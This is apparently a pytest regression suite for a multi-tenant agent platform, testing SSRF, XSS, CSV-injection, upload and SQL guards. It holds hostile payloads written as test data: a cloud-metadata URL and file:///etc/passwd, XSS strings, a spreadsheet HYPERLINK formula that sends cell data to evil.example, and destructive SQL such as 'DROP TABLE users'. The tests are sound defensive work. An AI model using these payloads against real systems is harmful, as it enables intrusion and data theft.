"""Regression tests: outbound base URLs, seats, member removal, platform config, logs, exports, uploads."""

import csv
import io
import logging
import sys
import uuid
from datetime import UTC, datetime
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock, patch

import pytest
from fastapi import FastAPI, HTTPException
from fastapi.testclient import TestClient
from pydantic import ValidationError

pytestmark = pytest.mark.unit

TENANT = uuid.uuid4()
VALIDATOR = "src.services.security.url_validator"
PUBLIC_IP = "93.184.216.34"


@pytest.fixture
def network():
    """Answer host lookups from a table (no DNS) and let each test say whether private targets are allowed."""
    hosts = {
        "api.vendor.example": [PUBLIC_IP],
        "langfuse.vendor.example": [PUBLIC_IP],
        "internal.vendor.example": ["10.0.0.7"],
        "qdrant": ["10.0.0.9"],
        "ollama.lan": ["192.168.1.20"],
    }
    state = SimpleNamespace(allow_private=False, hosts=hosts)
    with (
        patch(f"{VALIDATOR}.resolve_hostname", side_effect=lambda name: state.hosts.get(name, [])),
        patch(f"{VALIDATOR}.private_network_targets_allowed", side_effect=lambda: state.allow_private),
        patch(f"{VALIDATOR}._platform_service_endpoints", return_value=[("qdrant", 6333)]),
    ):
        yield state


# ---------------------------------------------------------------------------
# LLM api_base
# ---------------------------------------------------------------------------


class TestLlmApiBase:
    @pytest.mark.parametrize(
        "url",
        [
            "http://10.0.0.5:8000/v1",
            "http://127.0.0.1:11434",
            "http://169.254.169.254/latest/meta-data",
            "http://internal.vendor.example/v1",
            "http://qdrant:6333/collections?",
            "file:///etc/passwd",
            "http://api.vendor.example\\@10.0.0.5/v1",
        ],
    )
    def test_internal_targets_are_refused(self, network, url):
        from src.services.agents.llm_client import tenant_base_url_error

        assert tenant_base_url_error(url) is not None

    def test_public_host_is_accepted(self, network):
        from src.services.agents.llm_client import tenant_base_url_error

        assert tenant_base_url_error("https://api.vendor.example/v1") is None

    def test_name_that_does_not_resolve_is_left_to_fail_on_its_own(self, network):
        from src.services.agents.llm_client import tenant_base_url_error

        assert tenant_base_url_error("https://not-registered.example/v1") is None

    def test_self_hosted_deployment_keeps_private_models(self, network):
        from src.services.agents.llm_client import tenant_base_url_error

        network.allow_private = True

        assert tenant_base_url_error("http://ollama.lan:11434") is None
        assert tenant_base_url_error("http://127.0.0.1:11434") is None
        # ...but never the metadata address or the platform's own vector store
        assert tenant_base_url_error("http://169.254.169.254/latest") is not None
        assert tenant_base_url_error("http://qdrant:6333/collections?") is not None

    def test_client_is_not_built_for_an_internal_api_base(self, network):
        from src.services.agents.config import ModelConfig
        from src.services.agents.llm_client import MultiProviderLLMClient

        config = ModelConfig(provider="openai", model_name="m", api_key="k", api_base="http://10.0.0.5:8000/v1")

        with patch.dict(sys.modules, {"openai": MagicMock()}), pytest.raises(ValueError, match="api_base"):
            MultiProviderLLMClient(config)

    def test_client_is_built_for_a_public_api_base(self, network):
        from src.services.agents.config import ModelConfig
        from src.services.agents.llm_client import MultiProviderLLMClient

        config = ModelConfig(provider="openai", model_name="m", api_key="k", api_base="https://api.vendor.example/v1")
        openai = MagicMock()

        with patch.dict(sys.modules, {"openai": openai}):
            client = MultiProviderLLMClient(config)

        assert client.provider == "openai"
        assert openai.AsyncOpenAI.call_args.kwargs["base_url"] == "https://api.vendor.example/v1"

    def test_save_refuses_an_internal_api_base(self, network):
        from src.schemas.agent_llm_config import AgentLLMConfigCreate, AgentLLMConfigUpdate

        with pytest.raises(ValidationError, match="api_base"):
            AgentLLMConfigCreate(
                name="x", provider="openai", model_name="m", api_key="k", api_base="http://qdrant:6333/collections?"
            )
        with pytest.raises(ValidationError, match="api_base"):
            AgentLLMConfigUpdate(api_base="http://169.254.169.254/")

    def test_save_accepts_public_and_empty_api_base(self, network):
        from src.schemas.agent_llm_config import AgentLLMConfigCreate, AgentLLMConfigUpdate

        created = AgentLLMConfigCreate(
            name="x", provider="openai", model_name="m", api_key="k", api_base="https://api.vendor.example/v1"
        )

        assert created.api_base == "https://api.vendor.example/v1"
        assert AgentLLMConfigUpdate(name="renamed").api_base is None

    def test_existing_rows_can_still_be_listed(self, network):
        """The response model must not refuse a row saved before the check existed."""
        from src.schemas.agent_llm_config import AgentLLMConfigResponse

        now = datetime.now(UTC)
        row = AgentLLMConfigResponse(
            id=uuid.uuid4(),
            agent_id=uuid.uuid4(),
            tenant_id=TENANT,
            name="old",
            provider="litellm",
            model_name="m",
            api_base="http://10.0.0.5:8000/v1",
            created_at=now,
            updated_at=now,
        )

        assert row.api_base == "http://10.0.0.5:8000/v1"


# ---------------------------------------------------------------------------
# Per-agent Langfuse host
# ---------------------------------------------------------------------------


class TestLangfuseHost:
    def _config(self, host):
        return {"langfuse_host": host, "langfuse_public_key": "pk", "langfuse_secret_key": "sk"}

    def test_internal_host_gets_no_client_and_no_platform_fallback(self, network):
        from src.services.observability import langfuse_service as mod

        with patch.object(mod, "Langfuse") as langfuse_cls:
            service = mod.LangfuseService.for_agent(self._config("http://10.0.0.5:3000"))

        langfuse_cls.assert_not_called()
        assert service._is_agent_specific is True
        assert service.is_enabled is False

    def test_public_host_gets_its_own_client(self, network):
        from src.services.observability import langfuse_service as mod

        with patch.object(mod, "Langfuse") as langfuse_cls:
            service = mod.LangfuseService.for_agent(self._config("https://langfuse.vendor.example"))

        langfuse_cls.assert_called_once_with(public_key="pk", secret_key="sk", host="https://langfuse.vendor.example")
        assert service.is_enabled is True

    async def _update(self, observability_config):
        from src.controllers.agents import index
        from src.controllers.agents.models import UpdateAgentRequest

        agent = MagicMock()
        agent.id = uuid.uuid4()
        agent.tenant_id = TENANT
        agent.slug = agent.agent_name = "support-bot"
        agent.observability_config = None
        agent.llm_config = None
        result = MagicMock()
        result.scalar_one_or_none.return_value = agent
        db = AsyncMock()
        db.add = MagicMock()
        db.execute.return_value = result
        cache = MagicMock()
        cache.invalidate_agents_list = AsyncMock()
        cache.invalidate_agent = AsyncMock()
        with (
            patch.object(index, "get_agent_cache", return_value=cache),
            patch.object(index, "agent_manager") as manager,
            patch("src.services.agents.agent_version_service.create_version", new=AsyncMock()),
        ):
            manager.registry.contains.return_value = False
            await index.update_agent(
                agent_slug="support-bot",
                request=UpdateAgentRequest(observability_config=observability_config),
                tenant_id=TENANT,
                current_account=SimpleNamespace(id=uuid.uuid4()),
                db=db,
            )
        return agent

    async def test_update_refuses_an_internal_host(self, network):
        with pytest.raises(HTTPException) as exc:
            await self._update(self._config("http://169.254.169.254"))

        assert exc.value.status_code == 400
        assert "Langfuse host" in exc.value.detail

    async def test_update_stores_a_public_host(self, network):
        agent = await self._update(self._config("https://langfuse.vendor.example"))

        assert agent.observability_config["langfuse_host"] == "https://langfuse.vendor.example"


# ---------------------------------------------------------------------------
# Seat limit when an invitation is accepted
# ---------------------------------------------------------------------------


def _result(value):
    result = MagicMock()
    result.scalar_one_or_none.return_value = value
    return result


class TestSeatLimitOnAccept:
    def _service(self, extra_results=()):
        from src.models.team_invitation import InvitationStatus
        from src.services.team.team_service import TeamService

        account_id = uuid.uuid4()
        invitation = SimpleNamespace(
            tenant_id=TENANT,
            email="user@example.com",
            role="member",
            invited_by=uuid.uuid4(),
            status=InvitationStatus.PENDING,
            accepted_at=None,
        )
        account = SimpleNamespace(id=account_id, email="user@example.com", name="User", avatar_url=None)
        db = AsyncMock()
        db.add = MagicMock()
        # invitation, account, "already a member?", tenant row lock, then whatever follows
        db.execute.side_effect = [_result(invitation), _result(account), _result(None), MagicMock(), *extra_results]
        return TeamService(db), db, invitation, account_id

    async def test_full_team_refuses_the_invitation(self):
        from src.models.team_invitation import InvitationStatus
        from src.services.billing import PlanRestrictionError

        service, db, invitation, account_id = self._service()

        with patch("src.services.billing.PlanRestrictionService") as restriction_cls:
            restriction_cls.return_value.enforce_team_member_limit = AsyncMock(
                side_effect=PlanRestrictionError("Team member limit reached.")
            )
            with pytest.raises(PlanRestrictionError):
                await service.accept_invitation("token", str(account_id))

        restriction_cls.return_value.enforce_team_member_limit.assert_awaited_once_with(TENANT)
        db.add.assert_not_called()
        db.commit.assert_not_awaited()
        assert invitation.status == InvitationStatus.PENDING

    async def test_seat_count_is_taken_under_a_tenant_lock(self):
        service, db, _invitation, account_id = self._service()

        with patch("src.services.billing.PlanRestrictionService") as restriction_cls:
            restriction_cls.return_value.enforce_team_member_limit = AsyncMock(side_effect=RuntimeError("stop"))
            with pytest.raises(RuntimeError):
                await service.accept_invitation("token", str(account_id))

        from sqlalchemy.dialects import postgresql

        lock = str(db.execute.await_args_list[3].args[0].compile(dialect=postgresql.dialect()))
        assert "FROM tenants" in lock
        assert "FOR NO KEY UPDATE" in lock

    async def test_invitation_is_accepted_while_seats_remain(self):
        from src.models.team_invitation import InvitationStatus

        service, db, invitation, account_id = self._service(extra_results=[_result(None)])

        with patch("src.services.billing.PlanRestrictionService") as restriction_cls:
            restriction_cls.return_value.enforce_team_member_limit = AsyncMock()
            member = await service.accept_invitation("token", str(account_id))

        assert member["account_email"] == "user@example.com"
        assert invitation.status == InvitationStatus.ACCEPTED
        db.add.assert_called_once()

    async def test_route_answers_403_when_the_team_is_full(self):
        from src.controllers import teams
        from src.services.billing import PlanRestrictionError

        with patch.object(teams, "TeamService") as service_cls:
            service_cls.return_value.accept_invitation = AsyncMock(
                side_effect=PlanRestrictionError("Team member limit reached.")
            )
            with pytest.raises(HTTPException) as exc:
                await teams.accept_invitation(
                    request=SimpleNamespace(token="token"),
                    db=AsyncMock(),
                    current_account=SimpleNamespace(id=uuid.uuid4()),
                )

        assert exc.value.status_code == 403
        assert "limit" in exc.value.detail


# ---------------------------------------------------------------------------
# Removing a member
# ---------------------------------------------------------------------------


class TestMemberRemoval:
    def _service(self):
        from src.services.team.team_service import TeamService

        db = AsyncMock()
        db.execute.return_value = _result(SimpleNamespace())
        service = TeamService(db)
        service._authorize_member_change = AsyncMock()
        return service, db

    async def test_cached_membership_is_dropped(self):
        service, db = self._service()
        removed = uuid.uuid4()
        redis = AsyncMock()

        with patch("src.config.redis.get_redis_async", return_value=redis):
            await service.remove_team_member(TENANT, str(removed), actor_id=uuid.uuid4())

        db.delete.assert_awaited_once()
        db.commit.assert_awaited_once()
        # the exact key the auth dependency reads
        redis.delete.assert_awaited_once_with(f"membership:{removed}:{TENANT}")

    async def test_removal_still_succeeds_when_redis_is_down(self):
        service, db = self._service()

        with patch("src.config.redis.get_redis_async", side_effect=ConnectionError("redis down")):
            await service.remove_team_member(TENANT, str(uuid.uuid4()), actor_id=uuid.uuid4())

        db.commit.assert_awaited_once()


# ---------------------------------------------------------------------------
# Platform settings come from the platform row
# ---------------------------------------------------------------------------


class TestPlatformConfigSource:
    def _service(self, rows):
        from src.services.integrations.integration_config_service import IntegrationConfigService

        db = AsyncMock()
        db.execute.side_effect = [_result(row) for row in rows]
        with patch("src.services.integrations.integration_config_service.get_encryption_key") as key:
            from cryptography.fernet import Fernet

            key.return_value = Fernet.generate_key()
            return IntegrationConfigService(db), db

    async def test_tenant_row_of_platform_type_is_never_read(self):
        platform_row = SimpleNamespace(tenant_id=None)
        service, db = self._service([platform_row])

        config = await service.get_active_config(TENANT, "platform", "app_config")

        assert config is platform_row
        statements = [str(call.args[0]) for call in db.execute.await_args_list]
        assert statements
        assert all("tenant_id IS NULL" in statement for statement in statements)

    async def test_other_types_still_prefer_the_tenant_row(self):
        tenant_row = SimpleNamespace(tenant_id=TENANT)
        service, db = self._service([tenant_row])

        config = await service.get_active_config(TENANT, "email")

        assert config is tenant_row
        assert "tenant_id IS NULL" not in str(db.execute.await_args_list[0].args[0])


# ---------------------------------------------------------------------------
# Request URLs stay out of the logs
# ---------------------------------------------------------------------------


class TestHttpClientLogging:
    def test_httpx_request_lines_are_not_logged(self):
        import src.app as app_mod

        loggers = [logging.getLogger("httpx"), logging.getLogger("httpcore")]
        before = [logger.level for logger in loggers]
        root = logging.getLogger()
        root_filters = list(root.filters)
        try:
            for logger in loggers:
                logger.setLevel(logging.NOTSET)
            # basicConfig(force=True) would replace pytest's own handlers
            with patch.object(app_mod.logging, "basicConfig"):
                app_mod.setup_logging()

            for logger in loggers:
                assert logger.level == logging.WARNING
                assert not logger.isEnabledFor(logging.INFO)
        finally:
            for logger, level in zip(loggers, before, strict=True):
                logger.setLevel(level)
            root.filters[:] = root_filters


# ---------------------------------------------------------------------------
# POST /agents/execute
# ---------------------------------------------------------------------------


class TestExecuteRoute:
    def _agent(self):
        llm = SimpleNamespace(enabled=True, is_default=True, model_name="gpt-4o")
        return SimpleNamespace(
            id=uuid.uuid4(), tenant_id=TENANT, agent_name="bot", quota_pool="pool-a", llm_configs=[llm], llm_config=None
        )

    def _db(self, agent):
        db = AsyncMock()
        db.execute.return_value = _result(agent)
        return db

    def test_route_requires_admin(self):
        from src.controllers.agents.index import agents_index_router

        route = next(r for r in agents_index_router.routes if r.endpoint.__name__ == "execute_agent")
        gates = [dep.call for dep in route.dependant.dependencies if dep.call.__name__ == "check_role"]

        assert len(gates) == 1
        assert gates[0].__closure__ is not None
        from src.models import AccountRole

        assert AccountRole.ADMIN in [cell.cell_contents for cell in gates[0].__closure__]

    async def test_billing_refusal_stops_the_run(self):
        from src.controllers.agents import index
        from src.services.billing.chat_billing_service import (
            BillingErrorCode,
            BillingValidationError,
            BillingValidationResult,
        )

        agent = self._agent()
        code = next(iter(BillingErrorCode))
        refused = BillingValidationResult(is_valid=False, error=BillingValidationError(code, "No credits"))

        with (
            patch.object(index, "agent_manager") as manager,
            patch("src.services.billing.ChatBillingService") as billing_cls,
            patch("src.tasks.billing_tasks.deduct_credits_async") as deduct,
        ):
            manager.execute_agent = AsyncMock()
            billing_cls.return_value.validate_chat_request = AsyncMock(return_value=refused)
            with pytest.raises(HTTPException) as exc:
                await index.execute_agent(
                    request=SimpleNamespace(agent_slug="bot", input_data={}), tenant_id=TENANT, db=self._db(agent)
                )

        assert exc.value.status_code == 402
        assert exc.value.detail["error_code"] == code.value
        billing_cls.return_value.validate_chat_request.assert_awaited_once()
        kwargs = billing_cls.return_value.validate_chat_request.await_args.kwargs
        assert (kwargs["tenant_id"], kwargs["model_name"], kwargs["conversation_id"], kwargs["quota_pool"]) == (
            TENANT,
            "gpt-4o",
            None,
            "pool-a",
        )
        assert kwargs["agent_id"] == agent.id and kwargs["hold_id"]
        manager.execute_agent.assert_not_awaited()
        deduct.delay.assert_not_called()

    async def test_failed_billing_check_does_not_let_the_run_through(self):
        from src.controllers.agents import index

        with (
            patch.object(index, "agent_manager") as manager,
            patch("src.services.billing.ChatBillingService") as billing_cls,
        ):
            manager.execute_agent = AsyncMock()
            billing_cls.return_value.validate_chat_request = AsyncMock(side_effect=RuntimeError("db down"))
            with pytest.raises(HTTPException) as exc:
                await index.execute_agent(
                    request=SimpleNamespace(agent_slug="bot", input_data={}),
                    tenant_id=TENANT,
                    db=self._db(self._agent()),
                )

        assert exc.value.status_code == 500
        manager.execute_agent.assert_not_awaited()

    async def test_successful_run_is_charged_once(self):
        from src.controllers.agents import index
        from src.services.billing.chat_billing_service import BillingValidationResult

        agent = self._agent()

        with (
            patch.object(index, "agent_manager") as manager,
            patch("src.services.billing.ChatBillingService") as billing_cls,
            patch("src.tasks.billing_tasks.deduct_credits_async") as deduct,
        ):
            manager.execute_agent = AsyncMock(return_value={"status": "success"})
            billing_cls.return_value.validate_chat_request = AsyncMock(
                return_value=BillingValidationResult(is_valid=True)
            )
            response = await index.execute_agent(
                request=SimpleNamespace(agent_slug="bot", input_data={"q": 1}), tenant_id=TENANT, db=self._db(agent)
            )

        assert response.success is True
        deduct.delay.assert_called_once()
        charge = deduct.delay.call_args.kwargs
        assert charge["tenant_id"] == str(TENANT)
        assert charge["agent_id"] == str(agent.id)
        assert charge["action_type"] == "CHAT_MESSAGE_GPT4"
        assert charge["metadata"]["run_id"].startswith("execute_")

    async def test_failed_run_is_not_charged(self):
        from src.controllers.agents import index
        from src.services.billing.chat_billing_service import BillingValidationResult

        with (
            patch.object(index, "agent_manager") as manager,
            patch("src.services.billing.ChatBillingService") as billing_cls,
            patch("src.tasks.billing_tasks.deduct_credits_async") as deduct,
        ):
            manager.execute_agent = AsyncMock(return_value={"status": "error"})
            billing_cls.return_value.validate_chat_request = AsyncMock(
                return_value=BillingValidationResult(is_valid=True)
            )
            await index.execute_agent(
                request=SimpleNamespace(agent_slug="bot", input_data={}), tenant_id=TENANT, db=self._db(self._agent())
            )

        deduct.delay.assert_not_called()


# ---------------------------------------------------------------------------
# Invitation e-mail
# ---------------------------------------------------------------------------


class TestInvitationEmailHtml:
    async def _send(self, inviter_name, team_name):
        from src.services.integrations.email_service import EmailService

        with patch("src.services.integrations.email_service.IntegrationConfigService"):
            service = EmailService(AsyncMock())
        service.send_email = AsyncMock(return_value={"success": True})
        await service.send_team_invitation_email(
            to_email="victim@example.com",
            invitation_token="tok",
            inviter_name=inviter_name,
            team_name=team_name,
            role="member",
        )
        return service.send_email.await_args.kwargs

    async def test_names_cannot_add_markup(self):
        link = '<a href="https://evil.example">Reset your password</a>'
        sent = await self._send(inviter_name=link, team_name="<img src=x onerror=alert(1)>")

        html = sent["html_content"]
        assert '<a href="https://evil.example">' not in html
        assert "<img src=x" not in html
        assert "&lt;a href=&quot;https://evil.example&quot;&gt;Reset your password&lt;/a&gt;" in html
        assert "&lt;img src=x onerror=alert(1)&gt;" in html

    async def test_ordinary_names_read_as_before(self):
        sent = await self._send(inviter_name="Ada Lovelace", team_name="Analytical Engines")

        assert (
            "<strong>Ada Lovelace</strong> has invited you to join <strong>Analytical Engines</strong>"
            in (sent["html_content"])
        )
        assert '<span class="invite-value">Member</span>' in sent["html_content"]
        assert "Ada Lovelace has invited you to join Analytical Engines" in sent["text_content"]


# ---------------------------------------------------------------------------
# Audit-log CSV export
# ---------------------------------------------------------------------------


class TestAuditCsvExport:
    @pytest.mark.parametrize("value", ["=1+1", "+1", "-1", "@SUM(A1)", "\tx", "\rx"])
    def test_formula_like_cells_become_text(self, value):
        from src.controllers.activity_logs import _csv_text_cell

        assert _csv_text_cell(value) == "'" + value

    @pytest.mark.parametrize("value", ["Mozilla/5.0", "created agent", "", "10.0.0.1", "a=b"])
    def test_ordinary_cells_are_unchanged(self, value):
        from src.controllers.activity_logs import _csv_text_cell

        assert _csv_text_cell(value) == value

    def test_export_neutralises_request_supplied_fields(self):
        from src.controllers import activity_logs
        from src.core.database import get_async_db
        from src.middleware.auth_middleware import get_current_account, get_current_tenant_id
        from src.models.tenant import AccountRole

        log = SimpleNamespace(
            id=uuid.uuid4(),
            tenant_id=TENANT,
            account_id=uuid.uuid4(),
            action="login",
            resource_type="account",
            resource_id=None,
            description="@SUM(1+1)",
            ip_address="203.0.113.5",
            user_agent='=HYPERLINK("https://evil.example/?"&A2,"open")',
            status="success",
            created_at=datetime(2026, 9, 28, 12, 0, 0, tzinfo=UTC),
        )
        app = FastAPI()
        app.include_router(activity_logs.router)

        async def _db():
            yield AsyncMock()

        app.dependency_overrides[get_async_db] = _db
        app.dependency_overrides[get_current_account] = lambda: SimpleNamespace(id=uuid.uuid4())
        app.dependency_overrides[get_current_tenant_id] = lambda: TENANT

        with (
            patch.object(activity_logs, "ActivityLogService") as activity_cls,
            patch("src.services.team.team_service.TeamService") as team_cls,
            patch.object(activity_logs, "verify_chain", new=AsyncMock(return_value={"valid": True})),
        ):
            activity_cls.return_value = AsyncMock()
            activity_cls.return_value.list_logs.return_value = [log]
            team_cls.return_value = AsyncMock()
            team_cls.return_value.get_team_member.return_value = {"role": AccountRole.OWNER.value}
            response = TestClient(app).get("/api/v1/activity-logs/export?format=csv")

        assert response.status_code == 200
        row = next(csv.DictReader(io.StringIO(response.text)))
        assert row["user_agent"] == '\'=HYPERLINK("https://evil.example/?"&A2,"open")'
        assert row["description"] == "'@SUM(1+1)"
        assert row["action"] == "login"
        assert row["ip_address"] == "203.0.113.5"


# ---------------------------------------------------------------------------
# HTML uploads are not served as pages
# ---------------------------------------------------------------------------


class TestUploadedHtmlIsADownload:
    async def _attach(self, detected, filename):
        from src.services.chat import attachment_service as mod

        magic = MagicMock()
        magic.from_buffer.return_value = detected
        # only the one entry: patch.dict on the module table would un-load whatever the upload imports first
        with pytest.MonkeyPatch.context() as swap, patch.object(mod, "S3StorageService") as storage_cls:
            swap.setitem(sys.modules, "magic", magic)
            storage = storage_cls.return_value
            storage.upload_file.return_value = {"url": "s3://bucket/key"}
            storage.generate_presigned_url.return_value = "https://storage.test/signed"
            attachment = await mod.AttachmentService().upload_attachment(
                b"<script>alert(1)</script>", filename, detected, uuid.uuid4(), uuid.uuid4()
            )
        return attachment, storage.upload_file.call_args.kwargs

    async def test_chat_attachment_html_is_refused(self):
        with pytest.raises(ValueError, match="not supported"):
            await self._attach("text/html", "page.html")

    async def test_a_web_page_named_as_a_note_is_stored_as_an_opaque_download(self):
        attachment, stored = await self._attach("text/html", "page.md")

        assert stored["content_type"] == "application/octet-stream"
        assert stored["content_disposition"] == "attachment"
        # the chat treats it as the note its name says it is: text for the model, never a page
        assert attachment["file_type"] == "text/markdown"

    async def test_chat_attachment_image_is_still_shown_inline(self):
        attachment, stored = await self._attach("image/png", "photo.png")

        assert stored["content_type"] == "image/png"
        assert stored["content_disposition"] is None
        assert attachment["thumbnail_url"] == "https://storage.test/signed"

    async def _context_file(self, filename, content_type):
        from src.services.agents import context_file_processor as mod

        db = AsyncMock()
        db.add = MagicMock()
        count = MagicMock()
        count.scalar.return_value = 0
        db.execute.return_value = count
        with patch.object(mod, "S3StorageService") as storage_cls:
            storage = storage_cls.return_value
            storage.upload_file = MagicMock(return_value={"url": "s3://bucket/key"})
            storage.bucket_name = "bucket"
            processor = mod.AgentContextFileProcessor(db)
            processor.validate_agent_limits = AsyncMock(return_value=(True, None))
            processor._extract_text = AsyncMock(return_value="text")
            agent = SimpleNamespace(id=uuid.uuid4(), tenant_id=TENANT, agent_name="bot")
            record = await processor.process_file(
                agent, io.BytesIO(b"<script>alert(1)</script>"), filename, content_type
            )
        return record, storage.upload_file.call_args.kwargs

    async def test_context_file_html_is_stored_as_an_opaque_download(self):
        record, stored = await self._context_file("notes.html", "text/html")

        assert stored["content_type"] == "application/octet-stream"
        assert stored["content_disposition"] == "attachment"
        assert record.file_type == "text/html"

    async def test_context_file_text_keeps_its_type(self):
        _record, stored = await self._context_file("notes.txt", "text/plain")

        assert stored["content_type"] == "text/plain"
        assert stored["content_disposition"] is None


# ---------------------------------------------------------------------------
# Scheduled database queries
# ---------------------------------------------------------------------------


class TestScheduledQueryGuards:
    def _connection(self, host="db.vendor.example"):
        from src.models.database_connection import DatabaseConnectionType

        return SimpleNamespace(database_type=DatabaseConnectionType.POSTGRESQL, host=host, port=5432)

    def test_internal_target_is_refused_before_dialling(self):
        from src.services.scheduler import task_executor as mod

        with (
            patch(f"{VALIDATOR}.check_database_target", return_value="Host resolves to a private address") as check,
            patch.object(mod, "PostgreSQLConnector") as connector_cls,
            pytest.raises(ValueError, match="Database target is not allowed"),
        ):
            mod.scheduled_query_connector(self._connection("10.0.0.5"), "SELECT 1")

        assert check.call_args.args[1:] == ("10.0.0.5", 5432)
        connector_cls.assert_not_called()

    @pytest.mark.parametrize(
        "query", ["DROP TABLE users", "UPDATE users SET role = 'owner'", "SELECT 1; DELETE FROM users", "", None]
    )
    def test_only_a_read_only_statement_runs(self, query):
        from src.services.scheduler import task_executor as mod

        with (
            patch(f"{VALIDATOR}.check_database_target", return_value=None),
            patch.object(mod, "PostgreSQLConnector") as connector_cls,
            pytest.raises(ValueError),
        ):
            mod.scheduled_query_connector(self._connection(), query)

        connector_cls.assert_not_called()

    def test_select_runs_on_a_read_only_connection(self):
        from src.services.scheduler import task_executor as mod

        connection = self._connection()
        with (
            patch(f"{VALIDATOR}.check_database_target", return_value=None),
            patch.object(mod, "PostgreSQLConnector") as connector_cls,
        ):
            connector = mod.scheduled_query_connector(connection, "SELECT id FROM orders WHERE total > 10")

        connector_cls.assert_called_once_with(connection, read_only=True)
        assert connector is connector_cls.return_value

    def test_both_runners_go_through_the_guard(self):
        """The API-side executor and the Celery task each build their connector with the guarded helper."""
        import inspect

        from src.services.scheduler import task_executor
        from src.tasks import scheduled_tasks

        assert "scheduled_query_connector(db_connection, query)" in inspect.getsource(task_executor._run_query_sync)
        celery_source = inspect.getsource(scheduled_tasks)
        assert "scheduled_query_connector(connection, task.query)" in celery_source
        assert "PostgreSQLConnector(connection)" not in celery_source
